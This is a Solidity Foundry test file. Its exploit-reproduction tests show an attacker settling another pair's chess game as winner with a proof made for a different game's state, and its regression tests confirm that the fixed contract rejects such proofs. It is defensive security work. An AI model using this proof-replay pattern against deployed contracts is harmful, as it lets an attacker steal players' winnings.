// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/ChessSettlement.sol";

contract ExploitReproductionTest is Test {
    ChessSettlement settlement;
    MockVerifier    verifier;
    address         alice    = address(0xA11CE);
    address         bob      = address(0xB0B);
    address         attacker = address(0xBAD);
    address         victim   = address(0xBEEF);

    function setUp() public {
        verifier   = new MockVerifier();
        settlement = new ChessSettlement(address(verifier));
    }

    /// Attacker steals alice vs bob game using a proof from a different game
    function test_exploit_proof_for_wrong_game() public {
        // Alice and bob are playing — board at state A
        bytes32 stateA = keccak256("alice_bob_game_state");
        vm.prank(alice);
        uint256 targetGame = settlement.createGame(bob, stateA);

        // Attacker has their own valid game with a different board state
        bytes32 stateB = keccak256("attacker_victim_game_state");
        vm.prank(attacker);
        uint256 attackerGame = settlement.createGame(victim, stateB);

        // Attacker's proof: valid for their game (stateB → stateC)
        uint256[8] memory proof = [uint256(1),2,3,4,5,6,7,8];
        uint256[2] memory publicInputs = [
            uint256(uint256(stateB)),     // prev board = attacker's game state
            uint256(keccak256("stateC"))  // final board
        ];

        // Attacker submits proof for their game to settle alice/bob's game
        // The proof is valid (verifier accepts it) but it's for stateB, not stateA
        vm.prank(attacker);
        settlement.settleGame(
            targetGame,          // alice/bob's game
            attacker,            // attacker declares themselves winner
            proof,
            publicInputs         // proof for ATTACKER'S game state, not alice/bob's
        );

        (, , , bool settled, address winner) = settlement.games(targetGame);
        assertTrue(settled, "alice/bob game was settled");
        assertEq(winner, attacker, "attacker stole alice/bob game with foreign proof");
    }

    /// Demonstrates the proof IS cryptographically valid — it's not a forgery
    function test_proof_is_valid_but_for_wrong_game() public {
        bytes32 stateX = keccak256("game_x");
        uint256[8] memory proof = [uint256(1),2,3,4,5,6,7,8];
        uint256[2] memory pubIn = [uint256(uint256(stateX)), uint256(1)];

        // The verifier accepts it — proof is valid
        assertTrue(verifier.verify(proof, pubIn), "proof is cryptographically valid");

        // But it proves a transition FROM stateX — usable against any game at stateX
        // The contract doesn't check WHICH game is at stateX
    }
}

contract RegressionTest is Test {
    ChessSettlementFixed settlement;
    MockVerifier         verifier;
    address alice = address(0xA11CE);
    address bob   = address(0xB0B);

    function setUp() public {
        verifier   = new MockVerifier();
        settlement = new ChessSettlementFixed(address(verifier));
    }

    /// Proof for wrong game reverts with WrongGame
    function test_regression_wrong_game_proof_reverts() public {
        bytes32 stateA = keccak256("game_a_state");
        bytes32 stateB = keccak256("game_b_state");

        vm.prank(alice);
        uint256 gameA = settlement.createGame(bob, stateA);

        // Proof is for stateB, not stateA
        uint256[8] memory proof = [uint256(1),2,3,4,5,6,7,8];
        uint256[2] memory pubIn = [uint256(uint256(stateB)), uint256(1)];

        vm.expectRevert(ChessSettlementFixed.WrongGame.selector);
        settlement.settleGame(gameA, alice, proof, pubIn);
    }

    /// Correct proof settles correctly
    function test_regression_correct_proof_settles() public {
        bytes32 stateA = keccak256("game_a_state");
        vm.prank(alice);
        uint256 gameId = settlement.createGame(bob, stateA);

        uint256[8] memory proof = [uint256(1),2,3,4,5,6,7,8];
        uint256[2] memory pubIn = [uint256(uint256(stateA)), uint256(99)];

        settlement.settleGame(gameId, alice, proof, pubIn);

        (,,, bool settled, address winner) = settlement.games(gameId);
        assertTrue(settled);
        assertEq(winner, alice);
    }
}
